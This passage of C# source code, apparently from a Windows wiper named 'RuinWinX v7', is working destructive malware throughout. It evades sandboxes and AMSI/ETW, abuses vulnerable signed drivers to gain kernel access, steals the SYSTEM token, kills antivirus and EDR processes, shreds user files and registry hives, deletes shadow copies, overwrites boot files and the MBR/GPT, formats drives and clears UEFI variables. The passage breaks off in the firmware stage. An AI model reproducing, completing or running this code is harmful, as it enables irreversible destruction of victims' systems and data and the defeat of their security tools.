            (@"C:\Windows\System32\drivers\asmtxhci.sys",       @"\\.\asmtxhci",          DrvKind.Gdrv),
            (@"C:\Windows\System32\drivers\AsUpIO64.sys",       @"\\.\AsUpIO64",          DrvKind.AsrDrv),
            (@"C:\Windows\System32\drivers\lha.sys",            @"\\.\lha",               DrvKind.Gdrv),
            // AMD ATPEX driver — phys R/W via IOCTL 0x9C406144
            (@"C:\Windows\System32\drivers\atpex.sys",          @"\\.\atpex",             DrvKind.WinRing0),
            // SteelSeries / Razer — signed game peripheral drivers with phys access
            (@"C:\Windows\System32\drivers\ssFearEngine.sys",   @"\\.\FearEngine",        DrvKind.Gdrv),
            // Lenovo diagnostic driver — phys map/unmap
            (@"C:\Windows\System32\drivers\lenovodiagdriver.sys",@"\\.\LenovoDiagDriver", DrvKind.Gdrv),
        };

        private static bool  _admin;
        private static ulong _ntKernBase;
        private static ulong _eprocSystem;
        private static int   _filesDeleted, _filesFailed;

        // EPROCESS offsets — Win11 22H2 defaults; auto-detected at runtime
        public const ulong EPROC_UniqueProcessId    = 0x440;
        public const ulong EPROC_ActiveProcessLinks = 0x448;
        public const ulong EPROC_Token              = 0x4B8;
        public const ulong EPROC_DirectoryTableBase = 0x028;
        public const ulong EPROC_ImageFileName      = 0x5A8;

        // ════════════════════════════════════════════════════════════════════
        static async Task Main(string[] args)
        {
            try { Console.Title = "RuinWinX v7 — Super Storm"; } catch { }
            _admin = IsAdmin();
            Log.Info($"RuinWinX v7 — admin={_admin} pid={Environment.ProcessId}");

            if (SandboxCheck.IsInSandbox())
            {
                Thread.Sleep(Random.Shared.Next(5000, 15000));
                return;
            }

            EnableAllPrivileges();

            // [V7-A] Build indirect syscall stubs before any syscall usage
            _ = IndirectSyscall.NtTerminateProcess; // warm the stub cache
            _ = IndirectSyscall.NtOpenProcess;

            // [V7-H] Arm watchdog relaunch before anything that could kill us
            SelfHollow.ArmWatchdog();

            // V6 bypass stack
            SyscallUnhook.UnhookNtdll();
            EtwBlind.BlindUserland();
            AmsiFull.PatchAll();
            WintrustPatch.PatchWintrust();
            PeHeaderWipe.WipeSelfHeaders();

            // [V7-M] Watchdog thread — if any RunLayer times out, restart entire sequence
            using var globalCts   = new CancellationTokenSource();
            var watchdog = Task.Run(async () => {
                while (!globalCts.Token.IsCancellationRequested)
                {
                    await Task.Delay(TimeSpan.FromMinutes(30), globalCts.Token).ContinueWith(_ => { });
                    Log.Warn("[V7-M] watchdog: restarting destruction chain");
                    // On timeout: kick L0–L3 again asynchronously
                    _ = Task.Run(() => L0_Userland(CancellationToken.None));
                    _ = Task.Run(() => L1_Disk(CancellationToken.None));
                }
            });

            await RunLayer("STAGE0 Escalate",   ct => Stage0_Escalate(ct),   TimeSpan.FromMinutes(2));

            // [V7-B] Parallel race-load: try all drivers simultaneously
            await RunLayer("STAGE1 Kernel",     ct => Stage1_Kernel_RaceLoad(ct), TimeSpan.FromMinutes(5));

            if (KP.Ready)
            {
                await RunLayer("STAGE2 KernelPwn", ct => Stage2_KernelPwn(ct), TimeSpan.FromMinutes(5));
            }

            // [V7-K] Parallel destruction fan-out for L0+L1 (run simultaneously)
            var l0Task = RunLayer("L0 Userland", ct => L0_Userland(ct),  TimeSpan.FromMinutes(10));
            var l1Task = RunLayer("L1 Disk",     ct => L1_Disk(ct),       TimeSpan.FromMinutes(15));
            await Task.WhenAll(l0Task, l1Task);

            await RunLayer("L2 Firmware",   ct => L2_Firmware(ct),   TimeSpan.FromMinutes(5));
            await RunLayer("L3 Hardware",   ct => L3_Hardware(ct),   TimeSpan.FromMinutes(4));

            Log.Layer("FINAL CRASH");
            globalCts.Cancel();
            await Task.Delay(500);
            FinalCrash();
        }

        // ════════════════════════════════════════════════════════════════════
        //  RunLayer — timeout wrapper
        // ════════════════════════════════════════════════════════════════════
        private static async Task RunLayer(string name, Action<CancellationToken> fn,
            TimeSpan timeout)
        {
            Log.Layer(name);
            using var cts = new CancellationTokenSource(timeout);
            await Task.Run(() => { try { fn(cts.Token); } catch (OperationCanceledException)
                { Log.Warn($"[RL] {name} timed out"); } catch (Exception ex)
                { Log.Err($"[RL] {name}: {ex.Message}"); } }, cts.Token);
        }

        // ════════════════════════════════════════════════════════════════════
        //  STAGE 0 — token steal / SYSTEM escalation (V6 retained)
        // ════════════════════════════════════════════════════════════════════
        private static void Stage0_Escalate(CancellationToken ct)
        {
            foreach (var name in new[]{"winlogon","lsass","services"})
            {
                ct.ThrowIfCancellationRequested();
                foreach (var proc in Process.GetProcessesByName(name))
                {
                    try
                    {
                        var attr = new N.OBJECT_ATTRIBUTES();
                        var cid  = new N.CLIENT_ID { UniqueProcess = new IntPtr(proc.Id) };
                        int st   = N.NtOpenProcess(out IntPtr ph, N.TOKEN_ALL, ref attr, ref cid);
                        if (st != 0) continue;
                        if (!N.OpenProcessToken(ph, N.TOKEN_ALL, out IntPtr tok))
                        { N.CloseHandle(ph); continue; }
                        bool impOk = N.DuplicateTokenEx(tok, N.TOKEN_ALL, IntPtr.Zero, 2, 2, out IntPtr impTok);
                        if (impOk) { N.ImpersonateLoggedOnUser(impTok);
                                     Log.Ok($"[S0] impersonated {name}:{proc.Id}");
                                     N.CloseHandle(impTok); }
                        N.CloseHandle(tok); N.CloseHandle(ph);
                        return;
                    }
                    catch (Exception ex) { Log.Err($"[S0] {name}: {ex.Message}"); }
                }
            }
            Log.Warn("[S0] SYSTEM escalation failed — continuing as admin");
        }

        // ════════════════════════════════════════════════════════════════════
        //  [V7-B] STAGE 1 — parallel race-load
        //  Launches a Task per driver simultaneously; first to succeed wins.
        //  On systems where only one BYOVD driver is present, this cuts wait
        //  time by not iterating serially. On systems with many, whichever
        //  driver opens its handle first sets KP.Handle.
        // ════════════════════════════════════════════════════════════════════
        private static void Stage1_Kernel_RaceLoad(CancellationToken ct)
        {
            using var doneCts = new CancellationTokenSource();
            var tasks = _drivers.Select(d => Task.Run(() =>
            {
                if (doneCts.Token.IsCancellationRequested) return;
                if (!File.Exists(d.sys)) return;
                if (TryOpenDriver(d.sys, d.dev, d.kind)) doneCts.Cancel();
            })).ToArray();
            Task.WaitAll(tasks, ct);
            if (KP.Ready) { Log.Ok($"[V7-B] race-load winner: {KP.Kind}"); return; }

            // Fallback serial paths
            if (TryDropEmbeddedDriver(ct)) return;
            if (TryNtLoadDriver(ct))       return;
            TryDSEBypass(ct);
        }

        private static bool TryOpenDriver(string sys, string dev, DrvKind kind)
        {
            if (!TryLoadDriverSCM(sys)) return false;
            var h = N.CreateFileW(dev, N.GENERIC_RW, N.FILE_SHARE_NONE,
                IntPtr.Zero, N.OPEN_EXISTING, 0, IntPtr.Zero);
            if (h == IntPtr.Zero || h == new IntPtr(-1)) return false;
            lock (typeof(KP))
            {
                if (KP.Ready) { N.CloseHandle(h); return false; } // another thread won
                KP.Handle = h; KP.Kind = kind;
            }
            if (!VerifyPrimitive()) { N.CloseHandle(h); KP.Handle = IntPtr.Zero; KP.Kind = DrvKind.None; return false; }
            Log.Ok($"[S1] primitive: {dev} ({kind})");
            return true;
        }

        private static bool TryLoadDriverSCM(string sys)
        {
            try
            {
                IntPtr scm = N.OpenSCManager(null, null, N.SC_ALL);
                if (scm == IntPtr.Zero) return false;
                string name = Path.GetFileNameWithoutExtension(sys);
                IntPtr svc  = N.CreateService(scm, name, name, N.SC_ALL,
                    0x1, 0x3, 0x0, sys, null, IntPtr.Zero, null, null, null);
                if (svc == IntPtr.Zero) { N.CloseServiceHandle(scm); return true; }
                bool started = N.StartService(svc, 0, IntPtr.Zero);
                N.DeleteService(svc); N.CloseServiceHandle(svc); N.CloseServiceHandle(scm);
                return started || Marshal.GetLastWin32Error() == 1056;
            }
            catch { return false; }
        }

        private static bool TryDropEmbeddedDriver(CancellationToken ct)
        {
            var asm = Assembly.GetExecutingAssembly();
            using var stream = asm.GetManifestResourceStream("RuinWinX.res.gdrv");
            if (stream == null) return false;
            string dropPath = Path.Combine(
                Environment.GetFolderPath(Environment.SpecialFolder.System),
                "drivers", $"tmp{Random.Shared.Next(0x10000, 0x7FFFF):X}.sys");
            try
            {
                using (var fs = File.Create(dropPath)) stream.CopyTo(fs);
                bool ok = TryOpenDriver(dropPath, @"\\.\gdrv", DrvKind.Gdrv);
                try { File.Delete(dropPath); } catch { }
                return ok;
            }
            catch (Exception ex) { Log.Err($"[S1 drop] {ex.Message}"); return false; }
        }

        private static bool TryNtLoadDriver(CancellationToken ct)
        {
            var asm = Assembly.GetExecutingAssembly();
            using var stream = asm.GetManifestResourceStream("RuinWinX.res.gdrv");
            if (stream == null) return false;
            string svcName  = "RV7_" + Random.Shared.Next(0x10000, 0xFFFFF).ToString("X");
            string dropPath = Path.Combine(Path.GetTempPath(), svcName + ".sys");
            try
            {
                using (var fs = File.Create(dropPath)) stream.CopyTo(fs);
                string regPath  = $@"SYSTEM\CurrentControlSet\Services\{svcName}";
                using var key   = Registry.LocalMachine.CreateSubKey(regPath);
                if (key == null) return false;
                key.SetValue("Type",        1,                   RegistryValueKind.DWord);
                key.SetValue("Start",       3,                   RegistryValueKind.DWord);
                key.SetValue("ErrorControl",0,                   RegistryValueKind.DWord);
                key.SetValue("ImagePath",   $@"\??\{dropPath}", RegistryValueKind.ExpandString);
                string fullPath = $@"\Registry\Machine\{regPath}";
                var us = new N.UNICODE_STRING();
                N.RtlInitUnicodeString(ref us, fullPath);
                var pinnedStr = GCHandle.Alloc(fullPath, GCHandleType.Pinned);
                try
                {
                    us.Buffer = pinnedStr.AddrOfPinnedObject();
                    int status = N.NtLoadDriver(ref us);
                    if (status == 0 || status == unchecked((int)0xC0000603))
                    {
                        var h = N.CreateFileW(@"\\.\gdrv", N.GENERIC_RW, N.FILE_SHARE_NONE,
                            IntPtr.Zero, N.OPEN_EXISTING, 0, IntPtr.Zero);
                        if (h != IntPtr.Zero && h != new IntPtr(-1))
                        {
                            KP.Handle = h; KP.Kind = DrvKind.Gdrv;
                            if (VerifyPrimitive()) return true;
                            N.CloseHandle(h); KP.Handle = IntPtr.Zero;
                        }
                    }
                }
                finally { pinnedStr.Free(); }
                return false;
            }
            catch (Exception ex) { Log.Err($"[S1 NtLoad] {ex.Message}"); return false; }
            finally
            {
                try { Registry.LocalMachine.DeleteSubKeyTree(
                    $@"SYSTEM\CurrentControlSet\Services\{Path.GetFileNameWithoutExtension(dropPath)}", false); }
                catch { }
                try { File.Delete(dropPath); } catch { }
            }
        }

        private static void TryDSEBypass(CancellationToken ct)
        {
            Sh("bcdedit /set testsigning on",       ct);
            Sh("bcdedit /set nointegritychecks on", ct);
        }

        // ════════════════════════════════════════════════════════════════════
        //  STAGE 2 — kernel pwn (V6 retained + V7 extensions)
        // ════════════════════════════════════════════════════════════════════
        private static void Stage2_KernelPwn(CancellationToken ct)
        {
            _ntKernBase = GetKernelModuleBase("ntoskrnl.exe");
            if (_ntKernBase == 0) { Log.Err("[S2] cannot locate ntoskrnl"); return; }
            Log.Ok($"[S2] ntoskrnl @ {_ntKernBase:X}");

            KP._systemCR3 = KP.GetSystemCR3();
            if (KP._systemCR3 == 0) { Log.Err("[S2] CR3 scan failed"); return; }

            _eprocSystem = GetPsInitialSystemProcess();
            if (_eprocSystem == 0) { Log.Err("[S2] PsInitialSystemProcess failed"); return; }

            // [V7-E] ETW kernel blind — zero provider table links + patch EtwpEventWriteFull
            EtwBlind.BlindKernel(_ntKernBase, ct);

            StealSystemToken(ct);
            WipeKernelCallbacks(ct);

            // [V7-C] Cross-core CR4 patch via NMI shellcode + per-core MSR clear
            NmiCR4Patch.PatchAllCores(_ntKernBase, ct);

            // [V7-J] PPL zero on all processes (not just AV list)
            PplBypass.ClearAllAVPPL(_eprocSystem, ct);

            N.NtSetSystemInformation(0x62, IntPtr.Zero, 0);

            Log.Ok("[S2] kernel pwn complete");
        }

        // ════════════════════════════════════════════════════════════════════
        //  KERNEL HELPERS
        // ════════════════════════════════════════════════════════════════════
        public static ulong GetKernelExportVA_Public(string modName, string exportName)
            => GetKernelExportVA(modName, exportName);

        private static ulong GetKernelExportVA(string modName, string exportName)
        {
            ulong kernBase = GetKernelModuleBase(modName);
            if (kernBase == 0) return 0;
            ulong hdrPA = KP.VirtToPhys(kernBase);
            if (hdrPA == 0) return 0;
            IntPtr hdr = KP.GdrvMapPhys(hdrPA, 0x1000);
            if (hdr == IntPtr.Zero) return 0;
            try
            {
                int e_lfanew = Marshal.ReadInt32(hdr + 0x3C);
                int expRva   = Marshal.ReadInt32(hdr + e_lfanew + 0x88);
                uint expSize = unchecked((uint)Marshal.ReadInt32(hdr + e_lfanew + 0x8C));
                if (expRva == 0) return 0;
                ulong expPA = KP.VirtToPhys(kernBase + (ulong)expRva);
                if (expPA == 0) return 0;
                IntPtr expMap = KP.GdrvMapPhys(expPA, Math.Max(expSize, 0x2000));
                if (expMap == IntPtr.Zero) return 0;
                try
                {
                    int inPageOff = (int)(expRva & 0xFFF);
                    int numNames  = Marshal.ReadInt32(expMap + (0x18 - inPageOff));
                    int addrOff   = Marshal.ReadInt32(expMap + (0x1C - inPageOff));
                    int namesOff  = Marshal.ReadInt32(expMap + (0x20 - inPageOff));
                    int ordOff    = Marshal.ReadInt32(expMap + (0x24 - inPageOff));
                    for (int i = 0; i < numNames; i++)
                    {
                        int nameRva = Marshal.ReadInt32(expMap + (namesOff - expRva) + inPageOff + i * 4);
                        ulong namePA = KP.VirtToPhys(kernBase + (ulong)nameRva);
                        if (namePA == 0) continue;
                        IntPtr nameMap = KP.GdrvMapPhys(namePA, 128);
                        if (nameMap == IntPtr.Zero) continue;
                        var sb = new StringBuilder(64);
                        int j = 0; byte b;
                        while ((b = Marshal.ReadByte(nameMap + j)) != 0 && j < 64) { sb.Append((char)b); j++; }
                        KP.GdrvUnmapPhys(nameMap);
                        if (!sb.ToString().Equals(exportName, StringComparison.Ordinal)) continue;
                        ushort ord   = unchecked((ushort)Marshal.ReadInt16(expMap + (ordOff - expRva) + inPageOff + i * 2));
                        int    fnRva = Marshal.ReadInt32(expMap + (addrOff - expRva) + inPageOff + ord * 4);
                        return kernBase + (ulong)fnRva;
                    }
                }
                finally { KP.GdrvUnmapPhys(expMap); }
            }
            finally { KP.GdrvUnmapPhys(hdr); }
            return 0;
        }

        private static ulong GetPsInitialSystemProcess()
        {
            ulong va = GetKernelExportVA("ntoskrnl.exe", "PsInitialSystemProcess");
            if (va == 0) return 0;
            if (!KP.ReadVirt8(va, out ulong ptr)) return 0;
            return ptr;
        }

        private static void StealSystemToken(CancellationToken ct)
        {
            if (!KP.Ready || _eprocSystem == 0) return;
            if (!KP.ReadVirt8(_eprocSystem + EPROC_Token, out ulong sysTok)) return;
            sysTok &= ~0xFUL;
            ulong procEproc = GetCurrentEproc();
            if (procEproc != 0) KP.WriteVirt8(procEproc + EPROC_Token, sysTok);
            Log.Ok($"[S2] system token @ {sysTok:X} stolen");
        }

        private static ulong GetCurrentEproc()
        {
            uint myPid = N.GetCurrentProcessId();
            ulong flink = _eprocSystem + EPROC_ActiveProcessLinks;
            ulong cur = flink;
            for (int i = 0; i < 1024; i++)
            {
                if (!KP.ReadVirt8(cur, out ulong next)) break;
                if (next == 0 || next == flink) break;
                ulong eproc = next - EPROC_ActiveProcessLinks;
                if (!KP.ReadVirt8(eproc + EPROC_UniqueProcessId, out ulong pid)) { cur = next; continue; }
                if ((uint)pid == myPid) return eproc;
                cur = next;
            }
            return 0;
        }

        private static void WipeKernelCallbacks(CancellationToken ct)
        {
            if (!KP.Ready || _ntKernBase == 0) return;
            ulong ntEnd = _ntKernBase + 0x900000UL;
            int wiped = 0;
            ulong runStart = 0; int runLen = 0;
            for (ulong off = 0x200000; off < 0x900000; off += 8)
            {
                ct.ThrowIfCancellationRequested();
                if (!KP.ReadVirt8(_ntKernBase + off, out ulong val)) { runLen = 0; continue; }
                bool isEnc = (val != 0) && (val & 0xF) == 0xF;
                ulong dec  = val & ~(ulong)0xF;
                if (isEnc && dec >= _ntKernBase && dec < ntEnd)
                {
                    if (runLen == 0) runStart = off;
                    runLen++;
                    if (runLen >= 3)
                    {
                        if (runLen == 3)
                            for (ulong b = runStart; b < _ntKernBase + off; b += 8)
                                KP.WriteVirt8(b, 0);
                        KP.WriteVirt8(_ntKernBase + off, 0);
                        wiped++;
                    }
                }
                else runLen = 0;
            }
            Log.Ok($"[S2] callback wipe: {wiped} slots");
        }

        // ════════════════════════════════════════════════════════════════════
        //  L0 — USERLAND DESTRUCTION
        //  [V7] extended kill list + IndirectSyscall terminate path
        // ════════════════════════════════════════════════════════════════════
        private static void L0_Userland(CancellationToken ct)
        {
            KillAll(ct);
            var roots = new List<string> { @"C:\Users", @"C:\ProgramData" };
            uint drv = N.GetLogicalDrives();
            for (int i = 0; i < 26; i++)
            {
                if ((drv & (1u << i)) == 0) continue;
                string r = $"{(char)('A'+i)}:\\";
                try
                {
                    var di = new DriveInfo(r);
                    if (di.DriveType == DriveType.Fixed ||
                        di.DriveType == DriveType.Removable) roots.Add(r);
                }
                catch { }
            }
            foreach (var r in roots.Distinct()) { ct.ThrowIfCancellationRequested(); ShredDir(r, 0, ct); }
            foreach (var d in new[]{
                @"C:\Windows\Temp", @"C:\Windows\Prefetch", @"C:\Windows\Logs",
                @"C:\Windows\SoftwareDistribution", @"C:\Windows\System32\winevt\Logs",
                @"C:\Windows\System32\catroot", @"C:\Windows\System32\catroot2",
                @"C:\ProgramData\Microsoft\Windows Defender",
                @"C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection",
                @"C:\$Recycle.Bin",
            })
            { ct.ThrowIfCancellationRequested(); ShredDir(d, 0, ct); }
            ShredDir(Path.GetTempPath(), 0, ct);
            ShredRegistry(ct);
            Log.Ok($"[L0] {_filesDeleted} deleted, {_filesFailed} failed");
        }

        private static void KillAll(CancellationToken ct)
        {
            var names = new[]{
                "MsMpEng","NisSrv","MpCmdRun","WinDefend","SgrmBroker","WdNisSvc",
                "MsSense","MpDefenderCoreService","bdredline","bdservicehost","bdagent",
                "CSFalconService","SentinelAgent","CylanceSvc","ekrn","egui","avp",
                "SavService","Rtvscan","V3Svc","TmListen","McShield","avgnt","avguard",
                "taskmgr","procexp","procexp64","procmon","procmon64",
                "x64dbg","x32dbg","ida","ida64","windbg","ProcessHacker","SystemInformer",
                "Autoruns","Autoruns64","TCPView","TCPView64","Wireshark",
                "AvastSvc","aswidsagent","mbamservice","MBAMAgent",
                "esrv_svc","xagt","cbdefense","CbDefense",
                // [V7] additional EDR processes
                "CrowdStrike","falcon-sensor","elastic-agent","elastic-endpoint",
                "csc_ssm","HipsDaemon","HipsMain","vsserv","bdservicehost",
                "PandaAVEngine","360sd","360tray","ZhuDongFangYu","BaiduSdSvc",
            };
            foreach (var n in names)
            {
                if (ct.IsCancellationRequested) break;
                try
                {
                    foreach (var p in Process.GetProcessesByName(n))
                    {
                        // [V7-A] use indirect syscall terminate for harder-to-kill processes
                        try
                        {
                            var attr2 = new N.OBJECT_ATTRIBUTES();
                            var cid2  = new N.CLIENT_ID { UniqueProcess = new IntPtr(p.Id) };
                            IndirectSyscall.NtOpenProcess(out IntPtr ph,
                                N.PROCESS_TERM, ref attr2, ref cid2);
                            if (ph != IntPtr.Zero && ph != new IntPtr(-1))
                            {
                                IndirectSyscall.NtTerminateProcess(ph, 0xDEADDEAD);
                                N.CloseHandle(ph);
                                continue;
                            }
                        }
                        catch { }
                        try { p.Kill(true); } catch { }
                    }
                }
                catch { }
            }
        }

        private static void ShredDir(string path, int depth, CancellationToken ct)
        {
            if (!Directory.Exists(path) || depth > 20) return;
            try
            {
                // [V7-K] parallel file shred within a directory
                var files = Directory.EnumerateFiles(path, "*", SearchOption.TopDirectoryOnly).ToList();
                Parallel.ForEach(files, new ParallelOptions
                    { MaxDegreeOfParallelism = 4, CancellationToken = ct }, f =>
                {
                    try { TakeOwn(f); Overwrite7Pass(f, ct); File.Delete(f);
                          Interlocked.Increment(ref _filesDeleted); }
                    catch { Interlocked.Increment(ref _filesFailed); }
                });
                foreach (var d in Directory.EnumerateDirectories(path))
                    ShredDir(d, depth + 1, ct);
                try { Directory.Delete(path); } catch { }
            }
            catch { }
        }

        // [V7-G] 7-pass DoD 5220.22-M shred replacing 3-pass
        // Pass sequence: 0x00 / 0xFF / random / 0x00 / 0xFF / random / random
        private static readonly byte[][] _shredPatterns = {
            null!, null!, null!, null!  // placeholders — built dynamically
        };
        private static void Overwrite7Pass(string path, CancellationToken ct)
        {
            const int BUF = 1024 * 1024;
            try
            {
                long len = new FileInfo(path).Length;
                if (len == 0) return;
                using var fs = new FileStream(path, FileMode.Open, FileAccess.Write,
                    FileShare.None, BUF, FileOptions.WriteThrough | FileOptions.SequentialScan);
                var buf = new byte[BUF];
                // 7 passes
                for (int pass = 0; pass < 7; pass++)
                {
                    ct.ThrowIfCancellationRequested();
                    fs.Seek(0, SeekOrigin.Begin);
                    // pattern: 0=0x00, 1=0xFF, 2=random, 3=0x00, 4=0xFF, 5=random, 6=random
                    if (pass == 0 || pass == 3)       Array.Fill(buf, (byte)0x00);
                    else if (pass == 1 || pass == 4)  Array.Fill(buf, (byte)0xFF);
                    else                               RandomNumberGenerator.Fill(buf);
                    long done = 0;
                    while (done < len)
                    {
                        ct.ThrowIfCancellationRequested();
                        int chunk = (int)Math.Min(BUF, len - done);
                        fs.Write(buf, 0, chunk);
                        done += chunk;
                    }
                    fs.Flush();
                }
            }
            catch { }
        }

        private static void TakeOwn(string path)
        {
            try
            {
                if (!N.OpenProcessToken(N.GetCurrentProcess(), 0x0008, out IntPtr tok))
                { TakeOwnDaclOnly(path); return; }
                try
                {
                    N.GetTokenInformation(tok, 1, IntPtr.Zero, 0, out int needed);
                    if (needed <= 0) { TakeOwnDaclOnly(path); return; }
                    var buf = Marshal.AllocHGlobal(needed);
                    try
                    {
                        if (!N.GetTokenInformation(tok, 1, buf, needed, out _))
                        { TakeOwnDaclOnly(path); return; }
                        IntPtr sidPtr = Marshal.ReadIntPtr(buf, 0);
                        N.SetNamedSecurityInfo(path, N.SE_FILE_OBJECT, N.OWNER_SI,
                            sidPtr, IntPtr.Zero, IntPtr.Zero, IntPtr.Zero);
                    }
                    finally { Marshal.FreeHGlobal(buf); }
                }
                finally { N.CloseHandle(tok); }
                TakeOwnDaclOnly(path);
            }
            catch { }
        }

        private static void TakeOwnDaclOnly(string path) =>
            N.SetNamedSecurityInfo(path, N.SE_FILE_OBJECT, N.DACL_SI,
                IntPtr.Zero, IntPtr.Zero, IntPtr.Zero, IntPtr.Zero);

        private static void ShredRegistry(CancellationToken ct)
        {
            foreach (var k in new[]{
                @"HKEY_LOCAL_MACHINE\SOFTWARE",
                @"HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\SafeBoot",
                @"HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\CrashControl",
                @"HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Lsa",
                @"HKEY_LOCAL_MACHINE\SAM",
                @"HKEY_LOCAL_MACHINE\SECURITY",
                @"HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services",
                @"HKEY_CURRENT_USER\Software",
                @"HKEY_CURRENT_USER\Control Panel",
            })
            {
                ct.ThrowIfCancellationRequested();
                try
                {
                    var parts = k.Split('\\', 2);
                    RegistryKey? root = parts[0] switch {
                        "HKEY_LOCAL_MACHINE" => Registry.LocalMachine,
                        "HKEY_CURRENT_USER"  => Registry.CurrentUser,
                        _ => null,
                    };
                    root?.DeleteSubKeyTree(parts[1], false);
                    Log.Ok($"[L0] reg del {k}");
                }
                catch (Exception ex) { Log.Err($"[L0] reg {k}: {ex.Message}"); }
            }
        }

        // ════════════════════════════════════════════════════════════════════
        //  L1 — DISK DESTRUCTION (V6 retained + [V7-G] 7-pass on critical files)
        // ════════════════════════════════════════════════════════════════════
        private static void L1_Disk(CancellationToken ct)
        {
            Sh("vssadmin delete shadows /all /quiet", ct);
            Sh("wmic shadowcopy delete /nointeractive", ct);
            Sh("reagentc /disable", ct);
            Sh("powershell -c \"Disable-ComputerRestore -Drive 'C:\\'\"", ct);

            foreach (var d in new[]{ @"C:\Recovery", @"C:\Windows.old", @"C:\$WINDOWS.~BT" })
            { ct.ThrowIfCancellationRequested(); ShredDir(d, 0, ct); }

            foreach (var f in new[]{
                @"C:\bootmgr", @"C:\Boot\BCD",
                @"C:\EFI\Microsoft\Boot\BCD",   @"C:\EFI\Boot\bootx64.efi",
                @"C:\EFI\Boot\bootia32.efi",    @"C:\EFI\Microsoft\Boot\bootmgfw.efi",
                @"C:\EFI\Microsoft\Boot\winresume.efi",
                @"C:\Windows\System32\config\SYSTEM",
                @"C:\Windows\System32\config\SOFTWARE",
                @"C:\Windows\System32\config\SAM",
                @"C:\Windows\System32\config\SECURITY",
                @"C:\Windows\System32\config\DEFAULT",
                @"C:\Windows\System32\ntoskrnl.exe",
                @"C:\Windows\System32\hal.dll",
                @"C:\Windows\System32\winload.efi",
                @"C:\Windows\System32\lsass.exe",
                @"C:\Windows\System32\csrss.exe",
                @"C:\Windows\System32\smss.exe",
                @"C:\Windows\System32\wininit.exe",
            })
            {
                ct.ThrowIfCancellationRequested();
                try
                {
                    TakeOwn(f);
                    if (File.Exists(f))
                    { Overwrite7Pass(f, ct); File.Delete(f); Log.Ok($"[L1] wiped {f}"); }
                }
                catch (Exception ex) { Log.Err($"[L1] wipe {f}: {ex.Message}"); }
            }

            for (int i = 0; i < 8; i++) { ct.ThrowIfCancellationRequested(); WipeDriveEnds(i, 500L*1024*1024, ct); }
            for (int i = 0; i < 8; i++) { ct.ThrowIfCancellationRequested(); WipeMBR(i, ct); }

            foreach (var d in DriveInfo.GetDrives())
            {
                ct.ThrowIfCancellationRequested();
                if (d.DriveType != DriveType.Fixed && d.DriveType != DriveType.Removable) continue;
                Sh($"format {d.Name[0]}: /FS:NTFS /Q /Y /P:1", ct);
            }
            Sh("bcdedit /delete {bootmgr} /f", ct);
            Sh("bcdedit /delete {fwbootmgr} /f", ct);
        }

        private static void WipeMBR(int idx, CancellationToken ct)
        {
            string path = $@"\\.\PhysicalDrive{idx}";
            var h = N.CreateFileW(path, N.GENERIC_W, N.FILE_SHARE_RW,
                IntPtr.Zero, N.OPEN_EXISTING, N.NO_BUF_WT, IntPtr.Zero);
            if (h == IntPtr.Zero || h == new IntPtr(-1)) return;
            try
            {
                var junk = new byte[512];
                RandomNumberGenerator.Fill(junk);
                N.SetFilePointerEx(h, 0, out _, 0);
                N.WriteFile(h, junk, 512, out _, IntPtr.Zero);
                for (int s = 1; s < 34; s++)
                {
                    ct.ThrowIfCancellationRequested();
                    N.SetFilePointerEx(h, s * 512L, out _, 0);
                    N.WriteFile(h, junk, 512, out _, IntPtr.Zero);
                }
                Log.Ok($"[L1] MBR/GPT wiped PhysicalDrive{idx}");
            }
            finally { N.CloseHandle(h); }
        }

        private static void WipeDriveEnds(int idx, long wipeBytes, CancellationToken ct)
        {
            string path = $@"\\.\PhysicalDrive{idx}";
            var h = N.CreateFileW(path, N.GENERIC_W, N.FILE_SHARE_RW,
                IntPtr.Zero, N.OPEN_EXISTING, N.NO_BUF_WT, IntPtr.Zero);
            if (h == IntPtr.Zero || h == new IntPtr(-1)) return;
            var lb = Marshal.AllocHGlobal(8);
            try
            {
                bool ok = N.DeviceIoControl(h, 0x0007405C, IntPtr.Zero, 0, lb, 8, out _, IntPtr.Zero);
                if (!ok) return;
                long diskLen = Marshal.ReadInt64(lb);
                WriteBlock(h, 0, wipeBytes, ct);
                WriteBlock(h, Math.Max(0, diskLen - wipeBytes), wipeBytes, ct);
                Log.Ok($"[L1] drive ends wiped PhysicalDrive{idx} ({wipeBytes/1024/1024}MB each)");
            }
            finally { Marshal.FreeHGlobal(lb); N.CloseHandle(h); }
        }

        private static void WriteBlock(IntPtr h, long offset, long len, CancellationToken ct)
        {
            const int BUF = 512 * 1024;
            var buf = new byte[BUF];
            RandomNumberGenerator.Fill(buf);
            N.SetFilePointerEx(h, offset, out _, 0);
            long done = 0; int consecutive0 = 0;
            while (done < len)
            {
                ct.ThrowIfCancellationRequested();
                int chunk = (int)Math.Min(BUF, len - done);
                bool wr = N.WriteFile(h, buf, chunk, out int written, IntPtr.Zero);
                if (!wr || written == 0) { if (++consecutive0 > 2) break; continue; }
                consecutive0 = 0; done += written;
            }
        }

        // ════════════════════════════════════════════════════════════════════
        //  L2 — FIRMWARE DESTRUCTION (V6 UEFI var wipe + [V7-F] SPI flash)
        // ════════════════════════════════════════════════════════════════════
        private static void L2_Firmware(CancellationToken ct)
        {
            foreach (var (name, guid) in new[]{
                ("BootOrder",  "{8BE4DF61-93CA-11D2-AA0D-00E098032B8C}"),
                ("Boot0000",   "{8BE4DF61-93CA-11D2-AA0D-00E098032B8C}"),
                ("Boot0001",   "{8BE4DF61-93CA-11D2-AA0D-00E098032B8C}"),
                ("ConIn",      "{8BE4DF61-93CA-11D2-AA0D-00E098032B8C}"),
                ("ConOut",     "{8BE4DF61-93CA-11D2-AA0D-00E098032B8C}"),
                ("ErrOut",     "{8BE4DF61-93CA-11D2-AA0D-00E098032B8C}"),
                ("SecureBoot", "{8BE4DF61-93CA-11D2-AA0D-00E098032B8C}"),
                ("PlatformKey","{8BE4DF61-93CA-11D2-AA0D-00E098032B8C}"),
                ("KEK",        "{8BE4DF61-93CA-11D2-AA0D-00E098032B8C}"),
                ("db",         "{D719B2CB-3D3A-4596-A3BC-DAD00E67656F}"),
                ("dbx",        "{D719B2CB-3D3A-4596-A3BC-DAD00E67656F}"),
            })
            {
                ct.ThrowIfCancellationRequested();
                try
                {
                    N.SetFirmwareEnvironmentVariableW(name, guid, Array.Empty<byte>(), 0);
                    Log.Ok($"[L2] UEFI var cleared: {name}");
                }
                catch { }
            }

